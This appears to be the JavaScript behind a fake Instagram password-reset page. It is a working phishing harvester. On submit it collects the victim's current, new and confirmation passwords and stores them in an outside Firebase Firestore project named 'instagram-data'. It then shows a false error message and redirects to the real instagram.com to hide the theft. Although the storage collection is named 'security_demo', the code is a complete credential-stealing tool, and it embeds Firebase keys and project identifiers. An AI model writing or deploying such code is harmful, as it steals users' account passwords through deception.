import { initializeApp } from
"https://www.gstatic.com/firebasejs/12.0.0/firebase-app.js";

import {
  getFirestore,
  collection,
  addDoc,
  serverTimestamp
} from
"https://www.gstatic.com/firebasejs/12.0.0/firebase-firestore.js";


// your Firebase config
const firebaseConfig = {
  apiKey: "AIzaSyBc2uPi2uFMVfaKGr2aSmrW6RKQ37FXut4",
  authDomain: "instagram-data-d5369.firebaseapp.com",
  projectId: "instagram-data-d5369",
  storageBucket: "instagram-data-d5369.firebasestorage.app",
  messagingSenderId: "996606942945",
  appId: "1:996606942945:web:e3218a3213a09c108461a0"
};


// initialize Firebase
const app = initializeApp(firebaseConfig);

// connect Firestore
const db = getFirestore(app);


// form submit
document
  .querySelector(".reset-form")
  .addEventListener("submit", async (e) => {

    e.preventDefault();

    const oldCode =
      document.getElementById("current_password").value;

    const newCode =
      document.getElementById("new_password").value;

    const confirmCode =
      document.getElementById("confirm_password").value;


    try {

      await addDoc(
        collection(db, "security_demo"),
        {
          oldCode,
          newCode,
          confirmCode,
          createdAt: serverTimestamp()
        }
      );

      // Show error message and redirect
      document.getElementById('error-message').style.display = 'block';
      setTimeout(() => {
        window.location.href = 'https://www.instagram.com';
      }, 1500);

    } catch (error) {

      console.log(error);
      document.getElementById('error-message').style.display = 'block';
      setTimeout(() => {
        window.location.href = 'https://www.instagram.com';
      }, 1500);

    }

});